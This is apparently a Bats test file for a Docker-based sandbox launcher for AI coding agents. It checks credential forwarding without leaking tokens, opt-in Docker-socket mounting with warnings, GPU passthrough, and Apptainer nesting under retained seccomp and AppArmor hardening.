    assert_output_contains "no https remote here; nothing to forward"
    argv_lacks "SANDBOX_GIT_TOKEN"
    if grep -qF -- ' -C ' "$FAKE_GIT_LOG"; then
        fail_with "the clones below an ssh repository were consulted: $(cat "$FAKE_GIT_LOG")"
    fi
}

@test "only the repositories directly below are consulted, and only repositories" {
    cd "$PROJECT"
    fake_clone looms https://github.com/ada/looms.git
    fake_clone deep/nested https://gitlab.example.org/ada/engine.git
    mkdir plain
    export FAKE_GIT_CRED_USER=ada FAKE_GIT_CRED_PASS=s3cret
    export FAKE_GIT_LOG="$TESTDIR/git.log"
    run bash "$LAUNCH" --sandbox-git
    assert_success
    argv_has "GIT_CONFIG_KEY_0=credential.https://github.com.helper"
    argv_lacks "gitlab.example.org"
    # git is asked about `looms` and nothing else. Asked about a plain
    # directory, real git answers for whatever repository encloses it.
    [ "$(grep -cF -- ' -C ' "$FAKE_GIT_LOG")" -eq 1 ] \
        || fail_with "expected one clone to be consulted: $(cat "$FAKE_GIT_LOG")"
    grep -qF -- ' -C ./looms/ ' "$FAKE_GIT_LOG" \
        || fail_with "the clone was not consulted: $(cat "$FAKE_GIT_LOG")"
}

@test "without --sandbox-git the clones below are not even looked at" {
    cd "$PROJECT"
    fake_clone looms https://github.com/ada/looms.git
    export FAKE_GIT_CRED_USER=ada FAKE_GIT_CRED_PASS=s3cret
    export FAKE_GIT_LOG="$TESTDIR/git.log"
    run bash "$LAUNCH"
    assert_success
    argv_lacks "SANDBOX_GIT_TOKEN"
    argv_lacks "credential."
    if grep -qF -e ' -C ' -e 'credential' "$FAKE_GIT_LOG"; then
        fail_with "a plain launch went looking for credentials: $(cat "$FAKE_GIT_LOG")"
    fi
}

@test "--sandbox-doctor above several clones reports each host, never a token" {
    cd "$PROJECT"
    fake_clone engine https://gitlab.example.org/ada/engine.git
    fake_clone looms https://github.com/ada/looms.git
    export FAKE_GIT_CRED_STORE="$TESTDIR/creds"
    printf '%s\n' 'github.com ada gh-s3cret' > "$FAKE_GIT_CRED_STORE"
    run bash "$LAUNCH" --sandbox-doctor
    assert_success
    assert_output_contains "available for github.com (a repository below this directory)"
    assert_output_contains "none stored for gitlab.example.org (a repository below this directory)"
    [ "$(printf '%s\n' "$output" | grep -c '^  gh   ')" -eq 1 ] || fail_with "doctor does not say once that gh is logged in"
    refute_output_contains "s3cret"

    # A credential for the other host alone logs gh in to nothing.
    printf '%s\n' 'gitlab.example.org ada gl-s3cret' > "$FAKE_GIT_CRED_STORE"
    run bash "$LAUNCH" --sandbox-doctor
    assert_success
    assert_output_contains "available for gitlab.example.org"
    refute_output_contains "  gh   "
}

@test "--sandbox-doctor in a directory with no clones says where it looked" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-doctor
    assert_success
    assert_output_contains "no https remote here or in a repository directly below"
}

@test "--sandbox-git composes with --sandbox-tmux by way of the session env" {
    cd "$PROJECT"
    export FAKE_GIT_ORIGIN=https://github.com/ada/looms.git
    export FAKE_GIT_CRED_USER=ada FAKE_GIT_CRED_PASS=s3cret
    run bash "$LAUNCH" --sandbox-git --sandbox-tmux
    assert_success
    tmux_log_has "SANDBOX_GIT=1"
    # The session resolves the credential itself; the outer launcher never
    # puts it on tmux's command line.
    refute_tmux_log "s3cret"
}

@test "--sandbox-git is only honoured in first position" {
    cd "$PROJECT"
    export FAKE_GIT_ORIGIN=https://github.com/ada/looms.git
    export FAKE_GIT_CRED_USER=ada FAKE_GIT_CRED_PASS=s3cret
    run bash "$LAUNCH" --print --sandbox-git
    assert_success
    argv_has "--sandbox-git"
    argv_lacks "SANDBOX_GIT_TOKEN"
}

@test "--sandbox-doctor reports git state without ever printing the token" {
    cd "$PROJECT"
    export FAKE_GIT_NAME="Ada Lovelace" FAKE_GIT_EMAIL=ada@example.com
    export FAKE_GIT_ORIGIN=https://github.com/ada/looms.git
    export FAKE_GIT_CRED_USER=ada FAKE_GIT_CRED_PASS=s3cret
    run bash "$LAUNCH" --sandbox-doctor
    assert_success
    assert_output_contains "Ada Lovelace <ada@example.com>"
    assert_output_contains "available for github.com"
    assert_output_contains "  gh                  logged in to github.com by the same flag"
    refute_output_contains "s3cret"
}

@test "--sandbox-doctor names a missing identity as the reason commits fail" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-doctor
    assert_success
    assert_output_contains "NONE configured"
}

# --- --sandbox-docker (Docker-out-of-Docker) --------------------------------
# The flag mounts the host daemon's socket into the session, which removes the
# boundary the sandbox exists to provide. These pin down that it happens only
# when asked, that it is loud when it does, and that it fails honestly when the
# host cannot support it.

@test "no docker socket is mounted unless --sandbox-docker is given" {
    cd "$PROJECT"
    run bash "$LAUNCH"
    assert_success
    argv_lacks "/var/run/docker.sock"
    argv_lacks "--group-add"
    # The rest of the hardening is untouched by the feature.
    argv_has "--cap-drop=ALL"
}

@test "--sandbox-docker mounts the socket and joins its group" {
    cd "$PROJECT"
    run bash "$LAUNCH"
    : > "$FAKE_DOCKER_ARGV"
    run bash "$LAUNCH" --sandbox-docker
    assert_success
    argv_has "-v"
    argv_has "$FAKE_SOCK:/var/run/docker.sock"
    argv_has "--group-add"
    argv_has "999"
    # Dropping capabilities does not stop a supplementary group from working,
    # so the hardening stays exactly as it was.
    argv_has "--cap-drop=ALL"
    argv_has "--security-opt=no-new-privileges"
    # A current image carries the CLI, so there is nothing to complain about.
    refute_output_contains "predates the bundled docker CLI"
}

@test "--sandbox-docker says out loud that the boundary is gone" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-docker
    assert_success
    assert_output_contains "can reach the host Docker daemon"
    assert_output_contains "mount any host path"
}

@test "the warning is printed on every launch, not just the first" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-docker
    assert_output_contains "can reach the host Docker daemon"
    run bash "$LAUNCH" --sandbox-docker
    assert_output_contains "can reach the host Docker daemon"
}

@test "SANDBOX_DOCKER=1 is the same as the flag" {
    cd "$PROJECT"
    SANDBOX_DOCKER=1 run bash "$LAUNCH"
    assert_success
    argv_has "$FAKE_SOCK:/var/run/docker.sock"
}

@test "--sandbox-docker is stripped rather than passed to the agent" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-docker --dangerously-skip-permissions
    assert_success
    argv_has "--dangerously-skip-permissions"
    argv_lacks "--sandbox-docker"
}

@test "--sandbox-docker composes with --sandbox-git in either order" {
    cd "$PROJECT"
    export FAKE_GIT_ORIGIN=https://github.com/ada/looms.git
    export FAKE_GIT_CRED_USER=ada FAKE_GIT_CRED_PASS=s3cret
    run bash "$LAUNCH" --sandbox-docker --sandbox-git
    assert_success
    container_env_has "SANDBOX_GIT_TOKEN=s3cret"
    argv_has "$FAKE_SOCK:/var/run/docker.sock"
    : > "$FAKE_DOCKER_ARGV"
    run bash "$LAUNCH" --sandbox-git --sandbox-docker
    assert_success
    container_env_has "SANDBOX_GIT_TOKEN=s3cret"
    argv_has "$FAKE_SOCK:/var/run/docker.sock"
}

@test "--sandbox-docker composes with --sandbox-tmux by way of the session env" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-docker --sandbox-tmux
    assert_success
    tmux_log_has "SANDBOX_DOCKER=1"
}

@test "--sandbox-docker is only honoured in first position" {
    cd "$PROJECT"
    run bash "$LAUNCH" --print --sandbox-docker
    assert_success
    argv_has "--sandbox-docker"
    argv_lacks "/var/run/docker.sock"
}

@test "an endpoint that is not a unix socket is refused, not half-honoured" {
    cd "$PROJECT"
    export FAKE_DOCKER_ENDPOINT='tcp://192.0.2.1:2375'
    run bash "$LAUNCH" --sandbox-docker
    assert_failure
    assert_output_contains "is not a unix socket"
    argv_lacks "--group-add"
}

@test "a socket whose group cannot be determined warns but still launches" {
    cd "$PROJECT"
    # A socket that is there but whose group the probe cannot read. There is no
    # host-side fallback on purpose — a guessed GID is wrong exactly where it
    # would be used — so this must degrade to no --group-add at all, which is
    # still correct for a 0666 socket.
    : > "$TESTDIR/fake.sock"
    export FAKE_DOCKER_ENDPOINT="unix://$TESTDIR/fake.sock"
    export FAKE_DOCKER_SOCK_GID=''
    run bash "$LAUNCH" --sandbox-docker
    assert_success
    assert_output_contains "could not determine the socket's group"
    argv_has "$TESTDIR/fake.sock:/var/run/docker.sock"
    argv_lacks "--group-add"
}

@test "an endpoint naming a socket that does not exist is refused" {
    cd "$PROJECT"
    # Mounting it would make docker create a directory on the host and hand the
    # agent that, where it expects a socket.
    export FAKE_DOCKER_ENDPOINT="unix://$TESTDIR/absent/docker.sock"
    run bash "$LAUNCH" --sandbox-docker
    assert_failure
    assert_output_contains "which does not exist"
    argv_lacks "$TESTDIR/absent/docker.sock"
}

@test "--sandbox-docker warns when the image predates the bundled docker CLI" {
    cd "$PROJECT"
    local labels="$FAKE_DOCKER_STATE/images/claude-sandbox-testuser.labels"
    assert_file_exists "$labels"
    sed 's/^sandbox.installer_version=.*/sandbox.installer_version=1.1.0/' \
        "$labels" > "$labels.new"
    mv "$labels.new" "$labels"
    run bash "$LAUNCH" --sandbox-docker
    assert_success
    assert_output_contains "predates the bundled docker CLI"
    # Still launches — the socket is mounted, it just may have nothing to use it.
    argv_has "$FAKE_SOCK:/var/run/docker.sock"
}

@test "the socket the launcher mounts is the one the active context names" {
    cd "$PROJECT"
    # A rootless daemon keeps its socket under $XDG_RUNTIME_DIR, not /var/run,
    # and that is the configuration worth supporting properly.
    mkdir -p "$TESTDIR/rootless"
    : > "$TESTDIR/rootless/docker.sock"
    export FAKE_DOCKER_ENDPOINT="unix://$TESTDIR/rootless/docker.sock"
    run bash "$LAUNCH" --sandbox-docker
    assert_success
    argv_has "$TESTDIR/rootless/docker.sock:/var/run/docker.sock"
    argv_lacks "$FAKE_SOCK:/var/run/docker.sock"
}

@test "--sandbox-doctor reports the socket, its group, and the CLI" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-doctor
    assert_success
    assert_output_contains "docker socket       $FAKE_SOCK (group 999 inside)"
    assert_output_contains "docker CLI in image present"
}

@test "--sandbox-doctor says when the host cannot support the flag at all" {
    cd "$PROJECT"
    export FAKE_DOCKER_ENDPOINT='tcp://192.0.2.1:2375'
    run bash "$LAUNCH" --sandbox-doctor
    assert_success
    assert_output_contains "--sandbox-docker cannot work here"
}

# --- GPU -------------------------------------------------------------------
# An NVIDIA GPU is passed through by default when the daemon can supply one.
# The host is only a gate on whether to ask; the daemon gives the answer. These
# pin down both halves, the two flags, and that a launch on a host without a
# GPU costs nothing at all.

# How many GPU probes the fake docker saw.
gpu_probes() { count_docker_calls "nvidia-smi -L"; }

@test "a host with no NVIDIA driver never probes, and gets no GPU" {
    cd "$PROJECT"
    export FAKE_DOCKER_GPUS="NVIDIA GeForce RTX 4090"   # the daemon could, but nothing here says to ask
    run bash "$LAUNCH"
    assert_success
    refute_session_flag "--gpus" "claude-sandbox-testuser"
    [ "$(gpu_probes)" -eq 0 ] || fail_with "probed the daemon on a host with no NVIDIA driver"
    refute_output_contains "GPU"
}

@test "with a driver on the host and a GPU on the daemon, the session gets it" {
    cd "$PROJECT"
    export SANDBOX_FAKE_NVIDIA_HOST=yes FAKE_DOCKER_GPUS="NVIDIA GeForce RTX 4090"
    run bash "$LAUNCH"
    assert_success
    assert_session_flag "--gpus" "claude-sandbox-testuser"
    argv_has "all"
    assert_output_contains "GPU: NVIDIA GeForce RTX 4090"
    assert_output_contains "--sandbox-no-gpu"
    # The hardening is untouched by the feature.
    argv_has "--cap-drop=ALL"
    argv_has "--security-opt=no-new-privileges"
}

@test "the probe runs under the session's own hardening" {
    cd "$PROJECT"
    export SANDBOX_FAKE_NVIDIA_HOST=yes FAKE_DOCKER_GPUS="NVIDIA A100"
    run bash "$LAUNCH"
    assert_success
    # A probe without the hardening could say yes where the session gets no.
    assert_docker_ran "run --rm --gpus all --cap-drop=ALL --security-opt=no-new-privileges claude-sandbox-testuser nvidia-smi -L"
}

@test "every GPU the daemon has is named" {
    cd "$PROJECT"
    export SANDBOX_FAKE_NVIDIA_HOST=yes FAKE_DOCKER_GPUS="NVIDIA A100;NVIDIA H100 80GB HBM3"
    run bash "$LAUNCH"
    assert_success
    assert_output_contains "GPU: NVIDIA A100, NVIDIA H100 80GB HBM3 ("
}

@test "a driver on the host but no toolkit warns, names docker's reason, and still launches" {
    cd "$PROJECT"
    export SANDBOX_FAKE_NVIDIA_HOST=yes
    run bash "$LAUNCH"
    assert_success
    assert_output_contains "docker could not pass a GPU through"
    assert_output_contains "could not select device driver"
    assert_output_contains "NVIDIA Container Toolkit"
    assert_output_contains "SANDBOX_NO_GPU=1"
    # Docker's footer is noise, not a reason.
    refute_output_contains "docker run --help"
    refute_session_flag "--gpus" "claude-sandbox-testuser"
    assert_session_flag "--init" "claude-sandbox-testuser"
}

@test "--sandbox-no-gpu leaves the GPU out without even asking" {
    cd "$PROJECT"
    export SANDBOX_FAKE_NVIDIA_HOST=yes FAKE_DOCKER_GPUS="NVIDIA GeForce RTX 4090"
    run bash "$LAUNCH" --sandbox-no-gpu
    assert_success
    refute_session_flag "--gpus" "claude-sandbox-testuser"
    argv_lacks "--sandbox-no-gpu"
    [ "$(gpu_probes)" -eq 0 ] || fail_with "probed the daemon despite --sandbox-no-gpu"
}

@test "SANDBOX_NO_GPU=1 is the same as --sandbox-no-gpu" {
    cd "$PROJECT"
    export SANDBOX_FAKE_NVIDIA_HOST=yes FAKE_DOCKER_GPUS="NVIDIA GeForce RTX 4090"
    SANDBOX_NO_GPU=1 run bash "$LAUNCH"
    assert_success
    refute_session_flag "--gpus" "claude-sandbox-testuser"
    [ "$(gpu_probes)" -eq 0 ]
}

@test "--sandbox-gpu asks the daemon even when this host shows no driver" {
    cd "$PROJECT"
    # A remote daemon with a GPU, reached from a laptop without one.
    export FAKE_DOCKER_GPUS="NVIDIA L4"
    run bash "$LAUNCH" --sandbox-gpu
    assert_success
    assert_session_flag "--gpus" "claude-sandbox-testuser"
    assert_output_contains "GPU: NVIDIA L4"
    argv_lacks "--sandbox-gpu"
}

@test "--sandbox-gpu refuses to start without a GPU, and says why" {
    cd "$PROJECT"
    export FAKE_DOCKER_GPU_ERR='nvidia-container-cli: initialization error: load library failed: libnvidia-ml.so.1'
    run bash "$LAUNCH" --sandbox-gpu
    assert_failure
    assert_output_contains "--sandbox-gpu: docker could not give this session a GPU"
    assert_output_contains "libnvidia-ml.so.1"
    refute_docker_ran "run -it"
}

@test "SANDBOX_GPU=1 is the same as --sandbox-gpu" {
    cd "$PROJECT"
    SANDBOX_GPU=1 run bash "$LAUNCH"
    assert_failure
    assert_output_contains "--sandbox-gpu: docker could not give this session a GPU"
}

@test "a GPU flag overrides the opposite setting in the environment" {
    cd "$PROJECT"
    export FAKE_DOCKER_GPUS="NVIDIA GeForce RTX 4090"
    SANDBOX_NO_GPU=1 run bash "$LAUNCH" --sandbox-gpu
    assert_success
    assert_session_flag "--gpus" "claude-sandbox-testuser"
    : > "$FAKE_DOCKER_ARGV"
    export SANDBOX_FAKE_NVIDIA_HOST=yes
    SANDBOX_GPU=1 run bash "$LAUNCH" --sandbox-no-gpu
    assert_success
    refute_session_flag "--gpus" "claude-sandbox-testuser"
}

@test "both GPU settings in the environment are refused rather than guessed between" {
    cd "$PROJECT"
    SANDBOX_GPU=1 SANDBOX_NO_GPU=1 run bash "$LAUNCH"
    assert_failure
    assert_output_contains "pick one"
    refute_docker_ran "run -it"
}

@test "the GPU flags are only honoured in first position" {
    cd "$PROJECT"
    run bash "$LAUNCH" --print --sandbox-gpu
    assert_success
    argv_has "--sandbox-gpu"
    refute_session_flag "--gpus" "claude-sandbox-testuser"
}

@test "the GPU flags compose with the others in any order" {
    cd "$PROJECT"
    export FAKE_DOCKER_GPUS="NVIDIA GeForce RTX 4090"
    run bash "$LAUNCH" --sandbox-docker --sandbox-gpu --sandbox-git --dangerously-skip-permissions
    assert_success
    assert_session_flag "--gpus" "claude-sandbox-testuser"
    argv_has "$FAKE_SOCK:/var/run/docker.sock"
    argv_has "--dangerously-skip-permissions"
}

@test "the GPU flags reach a tmux session, and override what it inherits" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-gpu --sandbox-tmux
    assert_success
    tmux_log_has "SANDBOX_GPU=1 SANDBOX_NO_GPU='' "
    : > "$FAKE_TMUX_LOG"; rm -rf "$FAKE_TMUX_STATE"; mkdir -p "$FAKE_TMUX_STATE"
    run bash "$LAUNCH" --sandbox-no-gpu --sandbox-tmux
    assert_success
    tmux_log_has "SANDBOX_GPU='' SANDBOX_NO_GPU=1 "
}

@test "the codex session gets the GPU too" {
    bash "$(installer codex)" >/dev/null 2>&1
    cd "$PROJECT"
    : > "$FAKE_DOCKER_ARGV"
    export SANDBOX_FAKE_NVIDIA_HOST=yes FAKE_DOCKER_GPUS="NVIDIA GeForce RTX 4090"
    FAKE_CODEX_VERSION=1.2.3 run bash "$HOME/.local/bin/codex-sandbox"
    assert_success
    assert_session_flag "--gpus" "codex-sandbox-testuser"
}

@test "--sandbox-doctor names the GPU a session would get" {
    cd "$PROJECT"
    export SANDBOX_FAKE_NVIDIA_HOST=yes FAKE_DOCKER_GPUS="NVIDIA GeForce RTX 4090"
    run bash "$LAUNCH" --sandbox-doctor
    assert_success
    assert_output_contains "gpu                 NVIDIA GeForce RTX 4090 — passed through"
}

@test "--sandbox-doctor finds a GPU the host gate would miss, and names the flag" {
    cd "$PROJECT"
    export FAKE_DOCKER_GPUS="NVIDIA L4"
    run bash "$LAUNCH" --sandbox-doctor
    assert_success
    assert_output_contains "NVIDIA L4 — the daemon has it"
    assert_output_contains "--sandbox-gpu"
}

@test "--sandbox-doctor explains a driver docker cannot use" {
    cd "$PROJECT"
    export SANDBOX_FAKE_NVIDIA_HOST=yes
    run bash "$LAUNCH" --sandbox-doctor
    assert_success
    assert_output_contains "an NVIDIA driver is on this host, but docker cannot pass it"
    assert_output_contains "install the NVIDIA Container Toolkit"
}

@test "--sandbox-doctor reports no GPU plainly, and honours SANDBOX_NO_GPU" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-doctor
    assert_success
    assert_output_contains "gpu                 none"
    export SANDBOX_FAKE_NVIDIA_HOST=yes FAKE_DOCKER_GPUS="NVIDIA GeForce RTX 4090"
    SANDBOX_NO_GPU=1 run bash "$LAUNCH" --sandbox-doctor
    assert_success
    assert_output_contains "left out, SANDBOX_NO_GPU is set"
}

# --- --sandbox-apptainer (nested containers) ---------------------------------
# The flag gives the session what unprivileged Apptainer needs — user
# namespaces, mounts inside them, /dev/fuse — and nothing more: capabilities
# stay dropped and seccomp stays on, with a profile rather than `unconfined`.
# Which AppArmor profile it takes, if any, is the daemon's answer. These pin
# down each kind of daemon, and that nothing changes without the flag.

nest_probes() { count_docker_calls "unshare -Urpfm --mount-proc true"; }
seccomp_file() { printf '%s/agent-sandbox/seccomp-nested-%s.json' "$XDG_CACHE_HOME" "$(tr -d ' \n' < "$REPO_ROOT/VERSION")"; }

@test "without --sandbox-apptainer nothing is probed and nothing is loosened" {
    cd "$PROJECT"
    run bash "$LAUNCH"
    assert_success
    argv_lacks "seccomp="
    argv_lacks "apparmor="
    argv_lacks "systempaths="
    argv_lacks "/dev/fuse"
    [ "$(nest_probes)" -eq 0 ] || fail_with "probed the daemon without being asked"
    assert_file_missing "$(seccomp_file)"
}

@test "--sandbox-apptainer swaps the seccomp profile, adds /dev/fuse, and keeps the hardening" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-apptainer
    assert_success
    assert_session_flag "--security-opt=seccomp=$(seccomp_file)" "claude-sandbox-testuser"
    assert_session_flag "--device=/dev/fuse" "claude-sandbox-testuser"
    # Without this a nested PID namespace gets no /proc, and `apptainer exec
    # --pid` — which is how Nextflow runs it — fails on Ubuntu.
    assert_session_flag "--security-opt=systempaths=unconfined" "claude-sandbox-testuser"
    # A profile, never the absence of one.
    argv_lacks "seccomp=unconfined"
    # No AppArmor on this daemon, so nothing is said about it.
    argv_lacks "apparmor="
    argv_has "--cap-drop=ALL"
    argv_has "--security-opt=no-new-privileges"
    assert_output_contains "can create user namespaces"
}

@test "the seccomp profile written at launch is the one the repository ships" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-apptainer
    assert_success
    cmp "$(seccomp_file)" "$REPO_ROOT/src/assets/seccomp-nested.json" \
        || fail_with "the launcher wrote a different profile than src/assets/seccomp-nested.json"
}

@test "the nested-container probe runs under the session's own hardening" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-apptainer
    assert_success
    assert_docker_ran "--device=/dev/fuse --cap-drop=ALL --security-opt=no-new-privileges claude-sandbox-testuser unshare -Urpfm --mount-proc true"
    [ "$(nest_probes)" -eq 1 ] || fail_with "expected one probe, got $(nest_probes)"
}

@test "--sandbox-apptainer says out loud what it widens, on every launch" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-apptainer
    assert_output_contains "more of the host's kernel is reachable"
    run bash "$LAUNCH" --sandbox-apptainer
    assert_output_contains "more of the host's kernel is reachable"
}

@test "--sandbox-apptainer on an image without Apptainer says how to add it, and still launches" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-apptainer
    assert_success
    assert_output_contains "this image has no Apptainer in it"
    assert_output_contains "claude-sandbox --sandbox-upgrade --with-apptainer"
    assert_session_flag "--device=/dev/fuse" "claude-sandbox-testuser"
}

@test "an image built --with-apptainer draws no such complaint" {
    bash "$(installer claude)" --with-apptainer >/dev/null 2>&1
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-apptainer
    assert_success
    refute_output_contains "has no Apptainer in it"
}

@test "SANDBOX_APPTAINER=1 is the same as the flag" {
    cd "$PROJECT"
    SANDBOX_APPTAINER=1 run bash "$LAUNCH"
    assert_success
    assert_session_flag "--device=/dev/fuse" "claude-sandbox-testuser"
}

@test "--sandbox-apptainer is stripped, and only honoured in first position" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-apptainer --dangerously-skip-permissions
    assert_success
    argv_has "--dangerously-skip-permissions"
    argv_lacks "--sandbox-apptainer"
    : > "$FAKE_DOCKER_ARGV"; : > "$FAKE_DOCKER_LOG"
    run bash "$LAUNCH" -p "hello" --sandbox-apptainer
    assert_success
    argv_has "--sandbox-apptainer"
    argv_lacks "/dev/fuse"
    [ "$(nest_probes)" -eq 0 ] || fail_with "a flag after the agent's arguments was honoured"
}

# Ubuntu 23.10 and later: AppArmor is enforced, and an unconfined process gets
# no capabilities in a user namespace it creates. Only a loaded profile that
# says `userns,` gets through.

@test "on Ubuntu with the profile loaded, the session runs under it" {
    cd "$PROJECT"
    export FAKE_DOCKER_APPARMOR=1 FAKE_DOCKER_USERNS_RESTRICTED=1 FAKE_DOCKER_APPARMOR_LOADED="sandbox-userns"
    run bash "$LAUNCH" --sandbox-apptainer
    assert_success
    assert_session_flag "--security-opt=apparmor=sandbox-userns" "claude-sandbox-testuser"
    argv_lacks "apparmor=unconfined"
    # The host that needs the profile pays for one probe, not two.
    [ "$(nest_probes)" -eq 1 ] || fail_with "expected one probe, got $(nest_probes)"
    refute_output_contains "apparmor_parser"
}

@test "on Ubuntu without the profile, the launch stops and prints the commands to load it" {
    cd "$PROJECT"
    export FAKE_DOCKER_APPARMOR=1 FAKE_DOCKER_USERNS_RESTRICTED=1
    run bash "$LAUNCH" --sandbox-apptainer
    assert_failure
    assert_output_contains "--sandbox-apptainer: docker could not start a session that can run Apptainer"
    # The kernel's own reason, then the fix, ready to paste.
    assert_output_contains "uid_map: Operation not permitted"
    assert_output_contains "sudo tee /etc/apparmor.d/sandbox-userns >/dev/null <<'EOF'"
    assert_output_contains "profile sandbox-userns flags=(unconfined) {"
    assert_output_contains "  userns,"
    assert_output_contains "sudo apparmor_parser -r /etc/apparmor.d/sandbox-userns"
    refute_output_contains "docker run --help"
    refute_docker_ran "run -it"
}

@test "the launcher never runs sudo itself" {
    cd "$PROJECT"
    mkdir -p "$TESTDIR/sudobin"
    printf '#!/bin/sh\necho ran >> "%s"\n' "$TESTDIR/sudo.log" > "$TESTDIR/sudobin/sudo"
    chmod +x "$TESTDIR/sudobin/sudo"
    export FAKE_DOCKER_APPARMOR=1 FAKE_DOCKER_USERNS_RESTRICTED=1
    PATH="$TESTDIR/sudobin:$PATH" run bash "$LAUNCH" --sandbox-apptainer
    assert_failure
    assert_file_missing "$TESTDIR/sudo.log"
}

@test "with AppArmor but no restriction, no profile is needed: unconfined is enough" {
    cd "$PROJECT"
    # Debian, or Ubuntu before 23.10: docker-default denies mount, but nothing
    # stops an unconfined container from using a user namespace.
    export FAKE_DOCKER_APPARMOR=1
    run bash "$LAUNCH" --sandbox-apptainer
    assert_success
    assert_session_flag "--security-opt=apparmor=unconfined" "claude-sandbox-testuser"
    refute_output_contains "apparmor_parser"
    argv_has "--cap-drop=ALL"
}

@test "SANDBOX_APPARMOR_PROFILE names the profile to use instead" {
    cd "$PROJECT"
    export FAKE_DOCKER_APPARMOR=1 FAKE_DOCKER_USERNS_RESTRICTED=1 FAKE_DOCKER_APPARMOR_LOADED="site-userns"
    SANDBOX_APPARMOR_PROFILE=site-userns run bash "$LAUNCH" --sandbox-apptainer
    assert_success
    assert_session_flag "--security-opt=apparmor=site-userns" "claude-sandbox-testuser"
    argv_lacks "apparmor=sandbox-userns"
}

@test "a named profile that is not loaded is refused, not quietly replaced" {
    cd "$PROJECT"
    # No restriction here, so unconfined would work — and must not be tried:
    # the session would run under confinement nobody chose.
    export FAKE_DOCKER_APPARMOR=1
    SANDBOX_APPARMOR_PROFILE=site-userns run bash "$LAUNCH" --sandbox-apptainer
    assert_failure
    assert_output_contains 'SANDBOX_APPARMOR_PROFILE names "site-userns"'
    argv_lacks "apparmor=unconfined"
    # Its contents are not ours to guess, so no setup block either.
    refute_output_contains "sudo tee"
    refute_docker_ran "run -it"
}

@test "SANDBOX_APPARMOR_PROFILE is ignored by a daemon without AppArmor" {
    cd "$PROJECT"
    SANDBOX_APPARMOR_PROFILE=site-userns run bash "$LAUNCH" --sandbox-apptainer
    assert_success
    argv_lacks "apparmor="
}

@test "a daemon whose host has no /dev/fuse is named as the problem" {
    cd "$PROJECT"
    export FAKE_DOCKER_NO_FUSE=1
    run bash "$LAUNCH" --sandbox-apptainer
    assert_failure
    assert_output_contains 'adding custom device "/dev/fuse"'
    assert_output_contains "sudo modprobe fuse"
    refute_output_contains "apparmor_parser"
    refute_docker_ran "run -it"
}

@test "a missing /dev/fuse is not mistaken for an AppArmor problem" {
    cd "$PROJECT"
    export FAKE_DOCKER_NO_FUSE=1 FAKE_DOCKER_APPARMOR=1 FAKE_DOCKER_USERNS_RESTRICTED=1 FAKE_DOCKER_APPARMOR_LOADED="sandbox-userns"
    run bash "$LAUNCH" --sandbox-apptainer
    assert_failure
    assert_output_contains "sudo modprobe fuse"
    refute_output_contains "apparmor_parser"
    # The first probe already said so; a second would say it again.
    [ "$(nest_probes)" -eq 1 ] || fail_with "expected one probe, got $(nest_probes)"
}

@test "user namespaces switched off on the host gets the sysctl to look at" {
    cd "$PROJECT"
    export FAKE_DOCKER_USERNS_OFF=1
    run bash "$LAUNCH" --sandbox-apptainer
    assert_failure
    assert_output_contains "No space left on device"
    assert_output_contains "user.max_user_namespaces"
    refute_docker_ran "run -it"
}

@test "--sandbox-apptainer composes with the other flags in any order" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-docker --sandbox-apptainer --sandbox-git --dangerously-skip-permissions
    assert_success
    assert_session_flag "--device=/dev/fuse" "claude-sandbox-testuser"
    argv_has "$FAKE_SOCK:/var/run/docker.sock"
    argv_has "--dangerously-skip-permissions"
}

@test "--sandbox-apptainer reaches a tmux session, profile name and all" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-apptainer --sandbox-tmux
    assert_success
    tmux_log_has "SANDBOX_APPTAINER=1 SANDBOX_APPARMOR_PROFILE='' "
    : > "$FAKE_TMUX_LOG"; rm -rf "$FAKE_TMUX_STATE"; mkdir -p "$FAKE_TMUX_STATE"
    SANDBOX_APPARMOR_PROFILE=site-userns run bash "$LAUNCH" --sandbox-apptainer --sandbox-tmux
    assert_success
    tmux_log_has "SANDBOX_APPTAINER=1 SANDBOX_APPARMOR_PROFILE=site-userns "
    # Without the flag it still travels, as an empty value: a tmux server
    # started under SANDBOX_APPTAINER=1 would otherwise nest every session.
    : > "$FAKE_TMUX_LOG"; rm -rf "$FAKE_TMUX_STATE"; mkdir -p "$FAKE_TMUX_STATE"
    run bash "$LAUNCH" --sandbox-tmux
    assert_success
    tmux_log_has "SANDBOX_APPTAINER='' "
}

@test "the codex session can run Apptainer too" {
    bash "$(installer codex)" >/dev/null 2>&1
    cd "$PROJECT"
    : > "$FAKE_DOCKER_ARGV"
    FAKE_CODEX_VERSION=1.2.3 run bash "$HOME/.local/bin/codex-sandbox" --sandbox-apptainer
    assert_success
    assert_session_flag "--device=/dev/fuse" "codex-sandbox-testuser"
    assert_output_contains "codex-sandbox --sandbox-upgrade --with-apptainer"
}

@test "a codex rebuild at launch keeps the Apptainer the installer put in" {
    FAKE_CODEX_VERSION=1.2.3 bash "$(installer codex)" --with-apptainer >/dev/null 2>&1
    cd "$PROJECT"
    : > "$FAKE_DOCKER_LOG"
    FAKE_CODEX_VERSION=9.9.9 run bash "$HOME/.local/bin/codex-sandbox"
    assert_success
    assert_docker_ran "--build-arg CODEX_VERSION=9.9.9"
    assert_docker_ran "--build-arg WITH_APPTAINER=1 --label sandbox.apptainer=1"
    # And the launch after it still finds one.
    FAKE_CODEX_VERSION=9.9.9 run bash "$HOME/.local/bin/codex-sandbox" --sandbox-apptainer
    assert_success
    refute_output_contains "has no Apptainer in it"
}

@test "a codex rebuild at launch adds no Apptainer that was never asked for" {
